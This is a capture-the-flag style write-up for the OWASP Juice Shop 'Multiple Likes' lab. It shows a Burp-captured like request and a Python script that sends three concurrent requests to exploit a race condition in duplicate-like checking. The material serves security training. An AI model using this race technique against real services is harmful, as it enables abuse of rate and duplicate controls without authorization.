# Lab Objective

**Lab:** [Multiple Likes](https://pwning.owasp-juice.shop/companion-guide/undefined/part2/broken-anti-automation.html#_like_any_review_at_least_three_times_as_the_same_user)  
**Difficulty:** 6 star  
**Objective:** Exploit a race condition in the review functionality to like the same product review at least three times using a single user account.  
**Tools:** Burp Suite, Python 3, [Requests](https://pypi.org/project/requests)

## 1. Access OWASP Juice Shop

Open the OWASP Juice Shop application in your browser.

Log in using a registered user account. Any registered account can be used to perform this challenge.

## 2. Capture the Like Request

Navigate to any product page and locate its review section.

Select an existing review and click the **Like** button. In Burp capture the following request:

```http
POST /rest/products/reviews HTTP/1.1
```

The request contains a JSON body similar to:

```json
{
  "id": "9vGmGR7HT5MBudE22"
}
```

Send the request to **Repeater** for further analysis.

![2](./images/03-capture-like-request.png)

## 3. Test Request Replay Protection

In Burp Repeater, resend the captured request.

The application returns:

```http
HTTP/1.1 403 Forbidden
```

This indicates that the application prevents the same user from liking the same review more than once. The server associates the user's email address with the review to enforce this restriction.

![3](./images/04-replay-request.png)

## 4. Identify the Race Condition

The challenge cannot be completed by replaying the request sequentially, as the server rejects duplicate likes from the same user with `403 Forbidden`.

This points to a race condition (time-of-check to time-of-use) in the like functionality. To test this, we can send multiple like requests simultaneously rather than sequentially and observe whether more than one is accepted.

## 5. Prepare the Exploitation Script

Create a Python script named `exploit.py`. The script submits three requests simultaneously to the review endpoint.

```python
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

BASE_URL = "http://localhost:3000"
REVIEW_ID = "REPLACE_WITH_REVIEW_ID"
TOKEN = "REPLACE_WITH_BEARER_TOKEN"

URL = f"{BASE_URL}/rest/products/reviews"
HEADERS = {
    "Content-Type": "application/json",
    "Authorization": f"Bearer {TOKEN}"
}

def send_like():
    return requests.post(URL, json={"id": REVIEW_ID}, headers=HEADERS, timeout=10)

def main():
    print("[*] Sending three concurrent like requests...")
    with ThreadPoolExecutor(max_workers=3) as executor:
        futures = [executor.submit(send_like) for _ in range(3)]
        for future in as_completed(futures):
            try:
                response = future.result()
                print(f"[+] Status: {response.status_code}")
                print(f"[+] Response: {response.text}")
            except requests.RequestException as error:
                print(f"[-] Request failed: {error}")

if __name__ == "__main__":
    main()
```

Replace `REVIEW_ID` with the identifier of the selected product review and `TOKEN` with the authenticated user's Bearer token. The script uses Python's `ThreadPoolExecutor` to execute all three requests concurrently.

## 6. Execute the Race Condition Attack

Execute the script:

```bash
python3 exploit.py
```

All three requests pass the initial validation before the server updates the user's association with the review, allowing the like counter to increase three times.

![6](./images/06-concurrent-requests.png)

---

**Lab Completed Successfully.**

The Multiple Likes challenge was solved by exploiting a race condition in the review functionality. Three concurrent requests were processed within the server's validation window, allowing the same user to like a product review three times.